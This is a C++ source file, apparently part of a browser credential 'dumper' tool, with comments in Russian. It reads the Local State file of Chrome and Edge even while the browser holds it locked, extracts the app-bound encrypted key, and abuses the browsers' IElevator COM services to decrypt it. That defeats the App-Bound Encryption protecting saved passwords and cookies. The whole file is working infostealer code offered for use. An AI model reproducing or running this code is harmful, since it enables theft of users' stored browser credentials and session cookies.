#include "dumper.h"
#include <algorithm> 

bool dumper::com::init() {
    return SUCCEEDED(CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED));
};

bool dumper::com::createElevator(Microsoft::WRL::ComPtr<IElevator>& elevator, BrowserElevatorConfig& config) {
    return SUCCEEDED(CoCreateInstance(config.clsid, nullptr, CLSCTX_LOCAL_SERVER, config.iid, (void**)&elevator));
}

// Создание для Edge
bool dumper::com::createEdgeElevator(Microsoft::WRL::ComPtr<IEdgeElevatorFinal>& elevator, BrowserElevatorConfig& config) {
    return SUCCEEDED(CoCreateInstance(config.clsid, nullptr, CLSCTX_LOCAL_SERVER, config.iid, (void**)&elevator));
}

// Универсальный ProxyBlanket (принимает IUnknown)
bool dumper::com::setProxyBlanket(IUnknown* pUnknown) {
    // В оригинале у тебя было Microsoft::WRL::ComPtr<IElevator>& elevator, меняем на IUnknown*
    // чтобы работало и с IElevator, и с IEdgeElevatorFinal
    return SUCCEEDED(CoSetProxyBlanket(
        pUnknown,
        RPC_C_AUTHN_DEFAULT,
        RPC_C_AUTHZ_DEFAULT,
        COLE_DEFAULT_PRINCIPAL,
        RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
        RPC_C_IMP_LEVEL_IMPERSONATE,
        nullptr,
        EOAC_DYNAMIC_CLOAKING
    ));
}

// ... (base64 функции оставляем без изменений, они нормальные) ...
inline bool isBase64(unsigned char c) {
    return (isalnum(c) || (c == '+') || (c == '/'));
}

vector<uint8_t> dumper::base64::decode(string& encodedStr) {
    int in_len = (int)encodedStr.size();
    int i = 0, j = 0, in_ = 0;
    uint8_t char_array_4[4]{}, char_array_3[3]{};
    vector<uint8_t> decodedData;

    while (in_len-- && (encodedStr[in_] != '=') && isBase64(encodedStr[in_])) {
        char_array_4[i++] = encodedStr[in_]; in_++;
        if (i == 4) {
            for (i = 0; i < 4; i++) char_array_4[i] = (uint8_t)dumper::consts::BASE64_CHARS.find(char_array_4[i]);
            char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
            char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
            char_array_3[2] = ((char_array_4[2] & 0x3) << 6) + char_array_4[3];
            for (i = 0; i < 3; i++) decodedData.push_back(char_array_3[i]);
            i = 0;
        }
    }
    if (i) {
        for (j = i; j < 4; j++) char_array_4[j] = 0;
        for (j = 0; j < 4; j++) char_array_4[j] = (uint8_t)dumper::consts::BASE64_CHARS.find(char_array_4[j]);
        char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
        char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
        char_array_3[2] = ((char_array_4[2] & 0x3) << 6) + char_array_4[3];
        for (j = 0; j < i - 1; j++) decodedData.push_back(char_array_3[j]);
    }
    return decodedData;
}

vector<uint8_t> dumper::key::retrieveEncryptedKey(std::wstring& localStatePath) {
    // ЗАМЕНЯЕМ IFSTREAM НА WINAPI CREATEFILE
    // Чтобы читать файл, даже если он заблокирован браузером

    HANDLE hFile = CreateFileW(
        localStatePath.c_str(),
        GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hFile == INVALID_HANDLE_VALUE) return {};

    DWORD fileSize = GetFileSize(hFile, NULL);
    if (fileSize == INVALID_FILE_SIZE || fileSize == 0) {
        CloseHandle(hFile);
        return {};
    }

    string fileContent;
    fileContent.resize(fileSize);
    DWORD bytesRead = 0;
    if (!ReadFile(hFile, &fileContent[0], fileSize, &bytesRead, NULL)) {
        CloseHandle(hFile);
        return {};
    }
    CloseHandle(hFile);

    const string searchKey = "\"app_bound_encrypted_key\":\"";
    size_t keyStartPos = fileContent.find(searchKey);
    if (keyStartPos == std::string::npos) return {};

    keyStartPos += searchKey.length();
    size_t keyEndPos = fileContent.find("\"", keyStartPos);
    if (keyEndPos == string::npos) return {};

    string base64EncryptedKey = fileContent.substr(keyStartPos, keyEndPos - keyStartPos);
    vector<uint8_t> encryptedKeyWithHeader = base64::decode(base64EncryptedKey);

    if (encryptedKeyWithHeader.size() < sizeof(consts::keyPrefix) ||
        !std::equal(std::begin(consts::keyPrefix), std::end(consts::keyPrefix), encryptedKeyWithHeader.begin())) {
        return {};
    }

    return vector<uint8_t>(encryptedKeyWithHeader.begin() + sizeof(dumper::consts::keyPrefix), encryptedKeyWithHeader.end());
}

PBYTE dumper::key::decryptKey(Microsoft::WRL::ComPtr<IElevator> elevator, vector<uint8_t>& encryptedKey) {
    BSTR ciphertextData = SysAllocStringByteLen(reinterpret_cast<const char*>(encryptedKey.data()), (UINT)encryptedKey.size());
    BSTR plaintextData = nullptr;
    DWORD lastError = 0;

    if (!SUCCEEDED(elevator->DecryptData(ciphertextData, &plaintextData, &lastError))) {
        SysFreeString(ciphertextData);
        return NULL;
    }
    SysFreeString(ciphertextData);

    BYTE* decrypted_key = new BYTE[consts::keySize];
    memcpy(decrypted_key, (void*)plaintextData, consts::keySize);
    SysFreeString(plaintextData);

    return decrypted_key;
}

// Новая функция для Edge
PBYTE dumper::key::decryptKeyEdge(Microsoft::WRL::ComPtr<IEdgeElevatorFinal> elevator, vector<uint8_t>& encryptedKey) {
    BSTR ciphertextData = SysAllocStringByteLen(reinterpret_cast<const char*>(encryptedKey.data()), (UINT)encryptedKey.size());
    BSTR plaintextData = nullptr;
    DWORD lastError = 0;

    HRESULT hr = elevator->DecryptData(ciphertextData, &plaintextData, &lastError);
    SysFreeString(ciphertextData);

    if (FAILED(hr) || !plaintextData) return nullptr;

    BYTE* decrypted_key = new BYTE[consts::keySize];
    memcpy(decrypted_key, (void*)plaintextData, consts::keySize);
    SysFreeString(plaintextData);

    return decrypted_key;
}

PBYTE dumper::getAppBoundKey(BrowserElevatorConfig& config, std::wstring& localStatePath) {
    if (!com::init()) return NULL;

    auto encKey = key::retrieveEncryptedKey(localStatePath);
    if (encKey.empty()) return NULL;

    // Ветвление логики
    if (config.isEdge) {
        Microsoft::WRL::ComPtr<IEdgeElevatorFinal> elevator;
        if (!com::createEdgeElevator(elevator, config)) return NULL;
        if (!com::setProxyBlanket(elevator.Get())) return NULL; // .Get() возвращает IUnknown*
        return key::decryptKeyEdge(elevator, encKey);
    }
    else {
        Microsoft::WRL::ComPtr<IElevator> elevator;
        if (!com::createElevator(elevator, config)) return NULL;
        if (!com::setProxyBlanket(elevator.Get())) return NULL;
        return key::decryptKey(elevator, encKey);
    }
}